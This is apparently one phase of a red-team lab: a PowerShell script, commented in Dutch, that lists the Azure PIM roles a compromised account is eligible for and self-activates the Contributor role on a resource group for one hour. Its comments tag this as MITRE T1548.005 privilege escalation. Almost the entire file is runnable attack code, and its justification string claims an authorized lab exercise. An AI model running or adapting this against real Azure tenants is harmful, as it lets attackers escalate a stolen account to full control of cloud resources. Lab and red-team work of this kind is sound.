# ============================================================
# Fase 4 — PIM-misbruik: tijdelijke Contributor-rol activeren
# MITRE: T1548.005 (Abuse Elevation Control Mechanism: Temporary PIM)
# TACTIC: Privilege Escalation
# ============================================================
# Wat dit script doet:
#   - Controleert welke PIM-rollen beschikbaar zijn voor de aanvaller
#   - Activeert de Contributor-rol op de resource group
#   - Dit geeft volledige controle over alle Azure-resources
#
# Vereisten: Az PowerShell module, geldig access-token

param(
    [string]$SubscriptionId = "",
    [string]$ResourceGroup  = "healthbridge-lab-rg",
    [string]$PrincipalId    = ""   # Object-ID van het gecompromitteerde account
)

Write-Host "==> Fase 4: PIM-misbruik — privilege escalatie" -ForegroundColor Cyan
Write-Host "    MITRE: T1548.005 — Temporary PIM" -ForegroundColor Gray

Import-Module Az.Resources -ErrorAction Stop

$scope = "/subscriptions/$SubscriptionId/resourceGroups/$ResourceGroup"

# --- Beschikbare PIM-roltoewijzingen ophalen ---
Write-Host "==> Beschikbare eligible PIM-rollen voor principal: $PrincipalId ..."
$eligibleRoles = Get-AzRoleEligibilitySchedule -Scope $scope |
    Where-Object { $_.PrincipalId -eq $PrincipalId }

$eligibleRoles | ForEach-Object {
    Write-Host "    Eligible rol: $($_.RoleDefinitionDisplayName) — ID: $($_.Id)"
}

# Contributor-rol ID
$contributorRoleId = "b24988ac-6180-42a0-ab88-20f7382dd24c"

# --- PIM-rol activeren ---
Write-Host ""
Write-Host "==> Contributor-rol activeren voor 1 uur..."
$requestName = [guid]::NewGuid().ToString()

New-AzRoleAssignmentScheduleRequest `
    -Name           $requestName `
    -Scope          $scope `
    -RoleDefinitionId "/subscriptions/$SubscriptionId/providers/Microsoft.Authorization/roleDefinitions/$contributorRoleId" `
    -PrincipalId    $PrincipalId `
    -RequestType    "SelfActivate" `
    -ScheduleInfoStartDateTime (Get-Date) `
    -ExpirationDuration "PT1H" `
    -ExpirationType "AfterDuration" `
    -Justification  "Security assessment — authorized lab exercise"

Write-Host "    Contributor-rol actief voor 1 uur op: $scope" -ForegroundColor Green
Write-Host ""
Write-Host "==> Verificatie:"
Get-AzRoleAssignment -Scope $scope -ObjectId $PrincipalId |
    Select-Object RoleDefinitionName, ObjectId, Scope |
    Format-Table -AutoSize
